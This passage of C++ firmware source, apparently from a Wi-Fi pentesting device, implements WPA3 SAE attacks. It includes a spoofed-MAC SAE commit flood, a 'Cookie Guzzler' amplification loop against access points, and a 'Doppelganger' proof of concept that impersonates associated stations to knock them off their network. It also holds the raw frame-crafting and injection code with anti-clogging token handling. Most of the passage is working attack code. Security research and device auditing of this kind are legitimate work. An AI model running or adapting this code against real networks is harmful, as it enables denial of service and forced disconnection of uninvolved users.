            hash_found = true;
            break;
          }
        }
        
        // Add new hash if not seen before
        if (!hash_found && tracker.unique_ssid_count < MULTISSID_THRESHOLD) {
          int index = tracker.unique_ssid_count;
          tracker.ssid_hashes[index] = ssid_hash;
          tracker.unique_ssid_count = min(MULTISSID_THRESHOLD, tracker.unique_ssid_count + 1);
          wifi_scan_obj.multissid_trackers->set(ap_index, tracker);
        }

        // Check if this MAC now has enough unique SSIDs
        if (tracker.unique_ssid_count >= MULTISSID_THRESHOLD) {
          multi_ssid_ap = true;
        }
      }

      // If we found a multi SSID AP, report it
      if (multi_ssid_ap) {
        if (snifferPacket->payload[37] <= 0) {
          essid = "[hidden]";
        } else {
          for (int i = 0; i < snifferPacket->payload[37]; i++) {
            essid.concat((char)snifferPacket->payload[i + 38]);
          }
        }

        char addr[18];
        snprintf(addr, sizeof(addr), "%02X:%02X:%02X:%02X:%02X:%02X",
                mac_addr[0], mac_addr[1], mac_addr[2], 
                mac_addr[3], mac_addr[4], mac_addr[5]);

        // Add to confirmed Multi SSID list
        ConfirmedMultiSSID new_confirmed;
        memcpy(new_confirmed.mac, mac_addr, 6);
        new_confirmed.essid = essid;
        new_confirmed.channel = ap_channel;
        new_confirmed.rssi = snifferPacket->rx_ctrl.rssi;
        new_confirmed.ssid_count = wifi_scan_obj.multissid_trackers->get(ap_index).unique_ssid_count;
        new_confirmed.displayed = false;
        if (!marauder::memoryGuardedAdd(
                wifi_scan_obj.confirmed_multissid, new_confirmed)) return;

        String log_line = "MAC: " + String(addr) + 
                      " CH: " + String(ap_channel) +
                      " RSSI: " + String(snifferPacket->rx_ctrl.rssi) + 
                      " SSIDs: " + String(new_confirmed.ssid_count) +
                      " SSID: " + essid;
        log_line += "\n";
        delay(random(0, 10));
        Serial.print(log_line);

        display_string.concat("MAC: " + String(addr));
        display_string.concat(" CH: " + String(ap_channel));
        display_string.concat(" RSSI: " + String(snifferPacket->rx_ctrl.rssi));
        display_string.concat(" SSIDs: " + String(new_confirmed.ssid_count));
        display_string.concat(" SSID: " + screenName(essid));

        int temp_len = display_string.length();
        for (int i = 0; i < 40 - temp_len; i++) {
          display_string.concat(" ");
        }
        
        #ifdef HAS_SCREEN
          display_obj.queueLine(display_string);
        #endif
      }
    }
  }
}

void WiFiScan::saeAttackLoop(uint32_t currentTime) {
  for (int i = 0; i < access_points->size(); i++) { // Find selected APs
    AccessPoint access_point = access_points->get(i);
    if (access_point.selected) {
      if (this->set_channel != access_point.channel) // Set channel to AP's channel
        this->changeChannel(access_point.channel);

      uint8_t rand_source_mac[6];
      generateRandomMac(rand_source_mac);

      
      this->sendSAECommitFrame(access_point.bssid, rand_source_mac);
    }
  }

  #ifdef HAS_SCREEN
    if (currentTime - this->last_ui_update >= 1000) {
      this->last_ui_update = millis();

      uint8_t line_count = 0;
      display_obj.tft.fillRect(0,
                              (STATUS_BAR_WIDTH * 2) + 1 + EXT_BUTTON_WIDTH,
                              TFT_WIDTH,
                              TFT_HEIGHT - STATUS_BAR_WIDTH + 1,
                              TFT_BLACK);

      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 4) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
      #else
        display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 3) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
      #endif

      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setTextSize(3);
      #else
        display_obj.tft.setTextSize(2);
      #endif
      display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
      display_obj.tft.print(F("SAE TX: "));
      display_obj.tft.println(this->data_frames);

      display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
      display_obj.tft.print(F("SAE RX: "));
      display_obj.tft.println((String)this->mgmt_frames + "\n");

      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setTextSize(2);
      #else
        display_obj.tft.setTextSize(1);
      #endif

      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
      if (current_act)
        display_obj.tft.print(F("ACT: SET"));
      else
        display_obj.tft.print(F("ACT: NOT SET"));

    }
  #endif
}

// Cookie Guzzler (SAE muted-peer audit): per-target bursts of valid SAE
// Commits from one spoofed MAC at a time, never answering. Vulnerable APs
// retransmit their Commit/cookie frames; the on-screen amplification factor
// (RX/TX) is the finding.
void WiFiScan::guzzlerAttackLoop(uint32_t currentTime) {
  extern LinkedList<AccessPoint>* access_points;

  #if defined(HAS_ILI9341) || (defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) || \
      defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
    // Touch buttons drawn by RunSAEScan (same widgets as the beacon /
    // packet-monitor views): "-" and "+" step the TX rate by 5 commits/s
    // (5..100), Exit ends the attack.
    const int8_t guz_button = this->checkAnalyzerButtons(currentTime);
    if (guz_button == CHAN_MINUS_INDEX) {
      this->guz_rate = CookieGuzzler::step_rate(this->guz_rate, -1);
      this->last_ui_update = 0; // repaint the rate readout on the next pass
    }
    else if (guz_button == CHAN_PLUS_INDEX) {
      this->guz_rate = CookieGuzzler::step_rate(this->guz_rate, 1);
      this->last_ui_update = 0;
    }
    else if (guz_button == EXIT_BUTTON_INDEX) {
      this->StartScan(WIFI_SCAN_OFF);
      this->orient_display = true;
      return;
    }
  #endif

  bool any_selected = false;
  for (int i = 0; i < access_points->size(); i++) { // Find selected APs
    AccessPoint access_point = access_points->get(i);
    if (!access_point.selected) continue;
    any_selected = true;

    if (this->set_channel != access_point.channel) // Set channel to AP's channel
      this->changeChannel(access_point.channel);

    // Pacing from the touch-adjustable rate: one commit every
    // 1000/guz_rate ms per target, with catch-up capped at TX_PER_TICK
    // per loop pass so a stalled main loop cannot spiral.
    const uint16_t interval_ms = CookieGuzzler::rate_to_interval_ms(this->guz_rate);
    if (currentTime - access_point.guz_last_ms >= interval_ms) {
      if (currentTime - access_point.guz_last_ms >
          (uint32_t)interval_ms * CookieGuzzler::TX_PER_TICK * 2)
        access_point.guz_last_ms = currentTime; // resync after a long stall

      uint8_t sent = 0;
      while (currentTime - access_point.guz_last_ms >= interval_ms &&
             sent < CookieGuzzler::TX_PER_TICK) {
        bool mac_unset = true;
        for (int b = 0; b < 6; b++)
          if (access_point.guz_src[b]) { mac_unset = false; break; }

        // Rotate to a fresh spoofed MAC once the burst budget is spent, so the
        // AP keeps building new SAE instances instead of completing old ones.
        if (mac_unset || CookieGuzzler::burst_exhausted(access_point.guz_burst,
                                                        CookieGuzzler::DEFAULT_BURST_LEN)) {
          generateRandomMac(access_point.guz_src);
          access_point.guz_burst = 0;
        }

        // Muted peer: never echo the anti-clogging token back (include_act = false)
        if (this->sendSAECommitFrame(access_point.bssid, access_point.guz_src, false))
          access_point.guz_tx++;

        access_point.guz_burst++;
        access_point.guz_last_ms += interval_ms;
        sent++;
        delay(1); // yield between injections so touch/sniffer stay responsive
      }
      access_points->set(i, access_point);
    }
  }

  // Serial audit log: one line per target per second + measured aggregate TX
  if (currentTime - this->guz_last_serial_ms >= CookieGuzzler::UI_INTERVAL_MS) {
    this->guz_last_serial_ms = currentTime;
    uint32_t serial_total_tx = 0;
    for (int i = 0; i < access_points->size(); i++) {
      const AccessPoint access_point = access_points->get(i);
      if (!access_point.selected) continue;
      serial_total_tx += access_point.guz_tx;
      char stats[48];
      CookieGuzzler::format_stats(stats, sizeof(stats), access_point.guz_tx, access_point.guz_rx);
      const char* level = "LOW";
      switch (CookieGuzzler::amp_level(CookieGuzzler::amplification(access_point.guz_tx, access_point.guz_rx))) {
        case CookieGuzzler::AMP_MID:  level = "MID";  break;
        case CookieGuzzler::AMP_HIGH: level = "HIGH"; break;
        default: break;
      }
      Serial.println("GUZZLER " + access_point.essid + " " + String(stats) + " " + level);
    }
    this->guz_measured_rate = (uint16_t)(serial_total_tx - this->guz_prev_total_tx);
    this->guz_prev_total_tx = serial_total_tx;
    Serial.println("GUZZLER-RATE set:" + String(this->guz_rate) + "/s actual:" +
                   String(this->guz_measured_rate) + "/s");
  }

  #ifdef HAS_SCREEN
    if (currentTime - this->last_ui_update >= CookieGuzzler::UI_INTERVAL_MS) {
      this->last_ui_update = millis();

      display_obj.tft.fillRect(0,
                              (STATUS_BAR_WIDTH * 2) + 1 + EXT_BUTTON_WIDTH,
                              TFT_WIDTH,
                              TFT_HEIGHT - STATUS_BAR_WIDTH + 1,
                              TFT_BLACK);

      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 3) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
        display_obj.tft.setTextSize(2);
      #else
        display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
        display_obj.tft.setTextSize(1);
      #endif

      // Rate readout: SET = touch-adjusted target (per target), ACT = measured
      // aggregate commits/s actually injected over the last second.
      display_obj.tft.setTextSize(1);
      display_obj.tft.setTextColor(TFT_YELLOW, TFT_BLACK);
      display_obj.tft.println("RATE SET " + (String)this->guz_rate + "/s ACT " +
                              (String)this->guz_measured_rate + "/s");
      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setTextSize(2);
      #endif

      if (!any_selected) {
        display_obj.tft.setTextColor(TFT_ORANGE, TFT_BLACK);
        display_obj.tft.println(F("No targets selected"));
        return;
      }

      char stats[48];
      uint32_t total_tx = 0;
      uint32_t total_rx = 0;
      uint8_t shown = 0;
      uint8_t hidden = 0;
      // Two text rows per target; cap so the panel never scrolls off
      const uint8_t max_targets =
        #ifndef HAS_MINI_SCREEN
          6;
        #else
          10;
        #endif

      for (int i = 0; i < access_points->size(); i++) {
        const AccessPoint access_point = access_points->get(i);
        if (!access_point.selected) continue;

        total_tx += access_point.guz_tx;
        total_rx += access_point.guz_rx;

        if (shown >= max_targets) { hidden++; continue; }

        String name = access_point.essid.length() ? access_point.essid : macToString(access_point.bssid);
        name = name.substring(0, 14);
        display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
        display_obj.tft.println(name);

        CookieGuzzler::format_stats(stats, sizeof(stats), access_point.guz_tx, access_point.guz_rx);
        const CookieGuzzler::AmpLevel level =
            CookieGuzzler::amp_level(CookieGuzzler::amplification(access_point.guz_tx, access_point.guz_rx));
        uint16_t amp_color = TFT_WHITE;
        if (level == CookieGuzzler::AMP_MID) amp_color = TFT_ORANGE;
        else if (level == CookieGuzzler::AMP_HIGH) amp_color = TFT_RED;

        #ifndef HAS_MINI_SCREEN
          display_obj.tft.setTextSize(1);
        #endif
        display_obj.tft.setTextColor(amp_color, TFT_BLACK);
        display_obj.tft.println(String(stats));
        #ifndef HAS_MINI_SCREEN
          display_obj.tft.setTextSize(2);
        #endif
        shown++;
      }

      if (hidden > 0) {
        #ifndef HAS_MINI_SCREEN
          display_obj.tft.setTextSize(1);
        #endif
        display_obj.tft.setTextColor(TFT_SILVER, TFT_BLACK);
        display_obj.tft.println("+" + (String)hidden + " more");
        #ifndef HAS_MINI_SCREEN
          display_obj.tft.setTextSize(2);
        #endif
      }

      CookieGuzzler::format_stats(stats, sizeof(stats), total_tx, total_rx);
      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setTextSize(1);
      #endif
      display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
      display_obj.tft.println("TOTAL " + (String)stats);
    }
  #endif
}

/* ---------------------------------------------------------------------------
 * Doppelganger PoC (WIFI_ATTACK_DOPPELGANGER)
 *
 * Replays an SAE Commit impersonating an already-associated station and
 * watches for the paper's signature: the AP tears down the operating
 * client's state without any deauth on air. Verdicts come from the pure
 * state machine in Doppelganger.h; this layer only paces TX, classifies
 * received frames into events, and renders.
 * ------------------------------------------------------------------------- */
void WiFiScan::RunDoppelScan(uint8_t scan_mode, uint16_t color) {
  if (scan_mode != WIFI_ATTACK_DOPPELGANGER) return;

  this->setLEDMode(MODE_SNIFF);
  this->initMbedtls(); // sendSAECommitFrame draws random SAE scalars/points

  // Build the victim list once from the current target selection. Guided
  // attack plans drive it through the per-AP scope; plain CLI/menu starts
  // use selected stations, falling back to every station of a selected AP.
  extern LinkedList<AccessPoint>* access_points;
  this->doppel_target_count = 0;
  const uint32_t now_ms = millis();
  const bool guided = this->guided_attack_profile;

  for (int i = 0; i < access_points->size() && this->doppel_target_count < MAX_DOPPEL_TARGETS; i++) {
    const AccessPoint ap = access_points->get(i);
    if (!ap.selected) continue;

    // In guided plans an AP set to BROADCAST (or without station scope) has
    // no doppelgänger semantics; skip it.
    const bool all_stations = !guided || ap.attack_scope == ATTACK_AP_SCOPE_ALL_STATIONS;
    const bool pick_stations = guided && ap.attack_scope == ATTACK_AP_SCOPE_PICK_STATIONS;
    if (guided && !all_stations && !pick_stations) continue;

    bool any_selected_station = false;
    if (!guided) {
      for (int x = 0; x < ap.stations->size(); x++)
        if (stations->get(ap.stations->get(x)).selected) { any_selected_station = true; break; }
    }

    for (int x = 0; x < ap.stations->size() && this->doppel_target_count < MAX_DOPPEL_TARGETS; x++) {
      const Station st = stations->get(ap.stations->get(x));
      if (pick_stations || (!guided && any_selected_station)) {
        if (!st.selected) continue;
      }
      // Skip broadcast/multicast, the AP itself, and duplicates.
      if (st.mac[0] & 0x01) continue;
      bool dup = this->mac_cmp(st.mac, ap.bssid);
      for (uint8_t d = 0; !dup && d < this->doppel_target_count; d++)
        dup = this->mac_cmp(st.mac, this->doppel_targets[d].victim);
      if (dup) continue;

      DoppelTarget* tgt = &this->doppel_targets[this->doppel_target_count++];
      memcpy(tgt->victim, st.mac, 6);
      memcpy(tgt->bssid, ap.bssid, 6);
      tgt->channel = ap.channel;
      const String name = ap.essid.length() ? ap.essid : macToString(ap.bssid);
      strncpy(tgt->essid, name.c_str(), sizeof(tgt->essid) - 1);
      tgt->essid[sizeof(tgt->essid) - 1] = '\0';
      tgt->last_tx_ms = 0;
      tgt->last_reject = 0;
      Doppelganger::init_session(tgt->sess, now_ms);
    }
  }

  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_BLACK, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      display_obj.tft.drawCentreString(F("Doppelganger"),SCREEN_WIDTH / 2,16,2);
    #endif
    // Exit lives on the dedicated Exit button only: no touch-to-exit banner
    // (same contract as Cookie Guzzler). "-" / "+" re-arm the verdicts.
    this->prepareScanStage(TFT_GREEN, TFT_BLACK, false);
    display_obj.tftDrawChannelScaleButtons(set_channel, false);
    display_obj.tftDrawExitScaleButtons(false);
  #endif

  esp_wifi_init(&cfg);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  this->setWiFiMode(WIFI_MODE_STA, beaconSnifferCallback);
  this->changeChannel(this->doppel_target_count ? this->doppel_targets[0].channel : this->set_channel);
  this->wifi_initialized = true;
  this->doppel_last_serial_ms = 0;
  this->doppel_act_valid = false;
  this->current_act_len = 0; // never echo a token from a previous scan
  initTime = millis();
}

void WiFiScan::doppelRx(const uint8_t* frame, size_t len, const uint8_t* src_addr,
                        const uint8_t* dst_addr, uint8_t type) {
  if (this->doppel_target_count == 0) return;
  const uint32_t now = millis();

  for (uint8_t t = 0; t < this->doppel_target_count; t++) {
    DoppelTarget* tgt = &this->doppel_targets[t];
    const bool src_ap = this->mac_cmp(src_addr, tgt->bssid);
    const bool src_vic = this->mac_cmp(src_addr, tgt->victim);
    const bool dst_ap = this->mac_cmp(dst_addr, tgt->bssid);
    const bool dst_vic = this->mac_cmp(dst_addr, tgt->victim);

    if (type == WIFI_PKT_MGMT) {
      // SAE Commit from the AP to the victim address: our competing
      // instance's response once we have actually sent something.
      if (len >= 30 && frame[0] == 0xB0 && frame[24] == 0x03 && frame[26] == 0x01 &&
          src_ap && dst_vic) {
        if (tgt->sess.commits == 0) continue;
        const uint16_t status = this->le16(frame + 28);
        if (status == 0) {
          Doppelganger::apply_event(tgt->sess, Doppelganger::E_AP_COMMIT_OK, now);
        } else if (status == 76) {
          // Cache only the SC element VALUE (the frame carries its own group
          // and scalar elements before it) so the next commit echoes a
          // well-formed SC element.
          size_t i = 32;
          const uint8_t* sc = nullptr;
          size_t sc_len = 0;
          while (i + 1 < len) {
            const uint8_t id = frame[i];
            const uint8_t elen = frame[i + 1];
            if (i + 2 + (size_t)elen > len) break;
            if (id == 0x4C && elen > 0) { sc = frame + i + 2; sc_len = elen; break; }
            i += 2 + (size_t)elen;
          }
          if (sc && sc_len <= UINT16_MAX) {
            if (current_act) free(current_act);
            current_act = (uint8_t*)malloc(sc_len);
            if (current_act) {
              memcpy(current_act, sc, sc_len);
              this->current_act_len = (int)sc_len;
              memcpy(this->doppel_act_bssid, src_addr, 6);
              this->doppel_act_valid = true;
            }
          }
          Doppelganger::apply_event(tgt->sess, Doppelganger::E_AP_COMMIT_ACT, now);
        } else {
          tgt->last_reject = status;
          Doppelganger::apply_event(tgt->sess, Doppelganger::E_AP_COMMIT_FAIL, now);
        }
      }
      // Deauth/Disassoc between victim and AP: the kill signature if our
      // competing instance was live.
      else if ((frame[0] == 0xC0 || frame[0] == 0xA0) &&
               ((src_ap && dst_vic) || (src_vic && dst_ap))) {
        Doppelganger::apply_event(tgt->sess, Doppelganger::E_VICTIM_DISCONNECT, now);
      }
    }
    else if (type == WIFI_PKT_DATA && len >= 16) {
      // Any data frame touching the victim (uplink, downlink, or via WDS
      // addr3) proves it is still associated and serving traffic.
      if (this->mac_cmp(frame + 4, tgt->victim) ||
          this->mac_cmp(frame + 10, tgt->victim) ||
          this->mac_cmp(frame + 16, tgt->victim))
        Doppelganger::apply_event(tgt->sess, Doppelganger::E_VICTIM_ALIVE, now);
    }
  }
}

void WiFiScan::doppelAttackLoop(uint32_t currentTime) {
  #if defined(HAS_ILI9341) || (defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) || \
      defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
    // Exit ends the attack; "-" or "+" re-arm every verdict for another run.
    const int8_t doppel_button = this->checkAnalyzerButtons(currentTime);
    if (doppel_button == CHAN_MINUS_INDEX || doppel_button == CHAN_PLUS_INDEX) {
      for (uint8_t t = 0; t < this->doppel_target_count; t++) {
        Doppelganger::init_session(this->doppel_targets[t].sess, currentTime);
        this->doppel_targets[t].last_tx_ms = 0;
      }
      this->last_ui_update = 0;
    }
    else if (doppel_button == EXIT_BUTTON_INDEX) {
      this->StartScan(WIFI_SCAN_OFF);
      this->orient_display = true;
      return;
    }
  #endif

  // One competing commit per victim every EXCHANGE_INTERVAL_MS.
  for (uint8_t t = 0; t < this->doppel_target_count; t++) {
    DoppelTarget* tgt = &this->doppel_targets[t];
    if (currentTime - tgt->last_tx_ms < Doppelganger::EXCHANGE_INTERVAL_MS) continue;
    if (this->set_channel != tgt->channel) this->changeChannel(tgt->channel);
    const bool echo_act = this->doppel_act_valid && this->mac_cmp(this->doppel_act_bssid, tgt->bssid);
    if (this->sendSAECommitFrame(tgt->bssid, tgt->victim, echo_act))
      Doppelganger::apply_event(tgt->sess, Doppelganger::E_COMMIT_TX, millis());
    tgt->last_tx_ms = currentTime;
    delay(1); // yield so touch/sniffer stay responsive
  }

  // Serial audit: one line per victim per second.
  if (currentTime - this->doppel_last_serial_ms >= 1000) {
    this->doppel_last_serial_ms = currentTime;
    for (uint8_t t = 0; t < this->doppel_target_count; t++) {
      DoppelTarget* tgt = &this->doppel_targets[t];
      const Doppelganger::Verdict v = Doppelganger::refresh(tgt->sess, currentTime);
      char macs[18];
      snprintf(macs, sizeof(macs), "%02X:%02X:%02X:%02X:%02X:%02X",
               tgt->victim[0], tgt->victim[1], tgt->victim[2],
               tgt->victim[3], tgt->victim[4], tgt->victim[5]);
      char line[128];
      snprintf(line, sizeof(line), "DOPPEL %s %s %s tx=%lu apok=%lu act=%lu fail=%lu reject=%u alive_age=%lus",
               tgt->essid, macs, Doppelganger::verdict_str(v),
               (unsigned long)tgt->sess.commits, (unsigned long)tgt->sess.ap_ok,
               (unsigned long)tgt->sess.ap_act, (unsigned long)tgt->sess.ap_fail,
               (unsigned)tgt->last_reject,
               (tgt->sess.last_alive_ms && currentTime > tgt->sess.last_alive_ms)
                 ? (unsigned long)((currentTime - tgt->sess.last_alive_ms) / 1000) : 0);
      Serial.println(line);
    }
  }

  #ifdef HAS_SCREEN
    if (currentTime - this->last_ui_update >= 1000) {
      this->last_ui_update = millis();

      display_obj.tft.fillRect(0,
                              (STATUS_BAR_WIDTH * 2) + 1 + EXT_BUTTON_WIDTH,
                              TFT_WIDTH,
                              TFT_HEIGHT - STATUS_BAR_WIDTH + 1,
                              TFT_BLACK);

      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 3) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
        display_obj.tft.setTextSize(2);
      #else
        display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
        display_obj.tft.setTextSize(1);
      #endif

      if (this->doppel_target_count == 0) {
        display_obj.tft.setTextColor(TFT_ORANGE, TFT_BLACK);
        display_obj.tft.println(F("No victim targets"));
        display_obj.tft.setTextColor(TFT_SILVER, TFT_BLACK);
        display_obj.tft.setTextSize(1);
        display_obj.tft.println(F("Select AP + station(s)"));
        return;
      }

      #ifndef HAS_MINI_SCREEN
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_SILVER, TFT_BLACK);
        display_obj.tft.println(F("victim MAC / verdict   -/+ re-arm"));
        display_obj.tft.setTextSize(2);
      #else
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_SILVER, TFT_BLACK);
        display_obj.tft.println(F("victim / verdict (btns: re-arm)"));
      #endif

      for (uint8_t t = 0; t < this->doppel_target_count; t++) {
        DoppelTarget* tgt = &this->doppel_targets[t];
        const Doppelganger::Verdict v = tgt->sess.verdict;

        char macs[18];
        snprintf(macs, sizeof(macs), "%02X:%02X:%02X:%02X:%02X:%02X",
                 tgt->victim[0], tgt->victim[1], tgt->victim[2],
                 tgt->victim[3], tgt->victim[4], tgt->victim[5]);

        uint16_t color = TFT_WHITE;
        switch (v) {
          case Doppelganger::V_PROBING:
          case Doppelganger::V_OBSERVING: color = TFT_YELLOW; break;
          case Doppelganger::V_NO_RESPONSE: color = TFT_SILVER; break;
          case Doppelganger::V_REJECTED: color = TFT_ORANGE; break;
          case Doppelganger::V_VULNERABLE: color = TFT_RED; break;
          case Doppelganger::V_SURVIVED: color = TFT_GREEN; break;
          case Doppelganger::V_NO_BASELINE: color = TFT_CYAN; break;
          default: break;
        }

        #ifndef HAS_MINI_SCREEN
          display_obj.tft.setTextSize(1);
          display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
          display_obj.tft.println(String(macs) + " " + tgt->essid);
          display_obj.tft.setTextSize(2);
          display_obj.tft.setTextColor(color, TFT_BLACK);
          display_obj.tft.println(Doppelganger::verdict_str(v));
        #else
          display_obj.tft.setTextSize(1);
          display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
          display_obj.tft.print(String(macs) + " ");
          display_obj.tft.setTextColor(color, TFT_BLACK);
          display_obj.tft.println(Doppelganger::verdict_str(v));
        #endif
      }
    }
  #endif
}

inline uint16_t WiFiScan::le16(const uint8_t *p) {
  return (uint16_t)p[0] | ((uint16_t)p[1] << 8);
}

bool WiFiScan::sae_group_sizes(uint16_t group, size_t &scalar_len, size_t &element_len) {
  switch (group) {
    case 19: scalar_len = 32; element_len = 64; return true;   // P-256
    case 20: scalar_len = 48; element_len = 96; return true;   // P-384
    case 21: scalar_len = 66; element_len = 132; return true;  // P-521
    default: return false;
  }
}


bool WiFiScan::mac_cmp(const uint8_t *a, const uint8_t *b) {
  return memcmp(a, b, 6) == 0;
}

int WiFiScan::mbedtls_entropy_source(void *data, unsigned char *output, size_t len) {
  (void)data;

  esp_fill_random(output, len);

  return 0;
}

bool WiFiScan::initMbedtls() {
  const char *personalization = "initmbedtls";

  mbedtls_entropy_init(&entropy);
  mbedtls_ctr_drbg_init(&ctr_drbg);

  if (mbedtls_ctr_drbg_seed(&ctr_drbg, mbedtls_entropy_source, NULL, (const unsigned char *) personalization, strlen(personalization)) != 0)
    return false;

  mbedtls_ecp_group_init(&ecp_group);
  mbedtls_ecp_point_init(&ecp_point);
  mbedtls_mpi_init(&prec_int);

  if (mbedtls_ecp_group_load(&ecp_group, MBEDTLS_ECP_DP_SECP256R1) != 0)
    return false;

  return true;
}

bool WiFiScan::sendSAECommitFrame(uint8_t* targ_addr, uint8_t* src_addr, bool include_act) {
  uint8_t frame[256];
  uint8_t ecp_point_bin[65];
  size_t bin_len = 0;
  int write_bin_result = -1;

  memset(frame, 0, sizeof(frame));

  for (int i = 0; i < 32; i++) // Copy frame header
    frame[i] = sae_commit[i];

  for (int i = 0; i < 6; i++) { // Copy addresses
    frame[4 + i] = targ_addr[i];
    frame[10 + i] = src_addr[i];
    frame[16 + i] = targ_addr[i];
  }

  frame[30] = 0x13;  // SAE Group

  uint8_t *current_index = frame + 32;
  size_t scalar_len = 32;
  uint8_t scalar_be[32];

  if (mbedtls_mpi_fill_random(&prec_int, scalar_len, mbedtls_ctr_drbg_random, &ctr_drbg) != 0)
    return false;

  // Repeat only if invalid
  while (mbedtls_mpi_cmp_int(&prec_int, 1) <= 0 || mbedtls_mpi_cmp_mpi(&prec_int, &ecp_group.N) >= 0) {
    if (mbedtls_mpi_fill_random(&prec_int, scalar_len, mbedtls_ctr_drbg_random, &ctr_drbg) != 0)
      return false;
  }

  if (mbedtls_mpi_write_binary(&prec_int, scalar_be, scalar_len) != 0) return false;

  if (mbedtls_ecp_mul(&ecp_group, &ecp_point, &prec_int, &ecp_group.G, mbedtls_ctr_drbg_random, &ctr_drbg) != 0) return false;

  write_bin_result = mbedtls_ecp_point_write_binary(&ecp_group, &ecp_point, MBEDTLS_ECP_PF_UNCOMPRESSED, &bin_len, ecp_point_bin, sizeof(ecp_point_bin));

  if ((write_bin_result != 0) || (bin_len != 65)) return false;

  // 802.11 SAE commit content: Commit Scalar element (0x3C) and Commit
  // Circle element (0x3D); scalars and coordinates travel little-endian.
  // wpa_supplicant-style parsers reject the previous TLV-less big-endian
  // layout with a status != 0, so a commit could never take over a session.
  *current_index++ = 0x3C; // Commit Scalar
  *current_index++ = (uint8_t)scalar_len;
  for (int i = (int)scalar_len - 1; i >= 0; i--)
    *current_index++ = scalar_be[i];

  *current_index++ = 0x3D; // Commit Circle (uncompressed X||Y, no 0x04 prefix)
  *current_index++ = 64;
  for (int i = 32; i >= 1; i--) // X, little-endian
    *current_index++ = ecp_point_bin[i];
  for (int i = 64; i >= 33; i--) // Y, little-endian
    *current_index++ = ecp_point_bin[i];

  static const uint8_t sae_groups_ie[4] = {0x36, 0x02, 0x13, 0x00}; // SAE Groups: ECC-256 only
  memcpy(current_index, sae_groups_ie, sizeof(sae_groups_ie));
  current_index += sizeof(sae_groups_ie);

  // If an SC (anti-clogging) element value was cached, echo it back
  if (include_act && this->current_act_len > 0 && current_act != NULL &&
      this->current_act_len <= UINT8_MAX) {
    *current_index++ = 0x4C; // SC element

    *current_index++ = (uint8_t)this->current_act_len;

    memcpy(current_index, current_act, (size_t)this->current_act_len);
    current_index += this->current_act_len;
  }

  if (esp_wifi_80211_tx(WIFI_IF_STA, frame, current_index - frame, false) != ESP_OK)
    return false;

  this->data_frames++;

  return true;
}

/*
  return true if SAE commit 1 and NOT filtering APs
  return true if SAE commit 1 and filtering APs and match selected AP(s)
*/
bool WiFiScan::getSAEACT(const uint8_t *frame, size_t frame_len, uint16_t &group_out, size_t &act_len_out) {
  extern WiFiScan wifi_scan_obj;

  bool is_sae = false;
  uint8_t frame_header_len = 32;
  bool ap_found = false;

  // Filter on SAE commit
  if ((frame_len > frame_header_len) &&
      (frame[0] == 0xB0) &&
      (frame[24] == 0x03) &&
      (frame[26] == 0x01)) {
    is_sae = true;

    // Check if filtering on AP
    if (wifi_scan_obj.filterActive()) {
      uint8_t src_addr[6];
      wifi_scan_obj.getMAC(src_addr, frame, 10);
      for (int i = 0; i < access_points->size(); i++) {
        if (wifi_scan_obj.mac_cmp(src_addr, access_points->get(i).bssid)) {
          ap_found = true;
          break;
        }
      }

      if (!ap_found)
        return false;
    }

    // Filter on ACT required
    // Muted-peer (Cookie Guzzler) mode must never echo a token back: the
    // unanswered cookie is what drives the retransmissions we measure.
    if (frame[28] == 0x4C &&
        wifi_scan_obj.currentScanMode != WIFI_ATTACK_COOKIE_GUZZLER) {

      const uint8_t *act_index = nullptr;
      act_len_out = 0;

      // Scan the auth-frame elements for the SC (anti-clogging) element and
      // cache its value only, so echoes are well-formed TLVs.
      size_t i = frame_header_len;
      while (i + 1 < frame_len) {
        const uint8_t id = frame[i];
        const uint8_t elen = frame[i + 1];
        if (i + 2 + (size_t)elen > frame_len) break;
        if (id == 0x4C && elen > 0) { act_index = frame + i + 2; act_len_out = elen; break; }
        i += 2 + (size_t)elen;
      }

      // Copy ACT
      if (act_index && act_len_out != 0) {
        if (current_act)
          free(current_act);

        current_act = (uint8_t *)malloc(act_len_out);
        if (current_act) {
          memcpy(current_act, act_index, act_len_out);
        }
      }
    }
  }

  return is_sae;
}

bool WiFiScan::checkFlockOUI(const uint8_t mac[6]) {
  size_t oui_count = sizeof(oui_list) / sizeof(oui_list[0]);

  for (size_t i = 0; i < oui_count; i++) {
    if (memcmp(mac, oui_list[i], 3) == 0) {
      return true;
    }
  }
  return false;
}

bool WiFiScan::checkFlockWiFiOUI(const uint8_t mac[6]) {
  for (size_t i = 0; i < FLOCK_WIFI_OUI_COUNT; i++) {
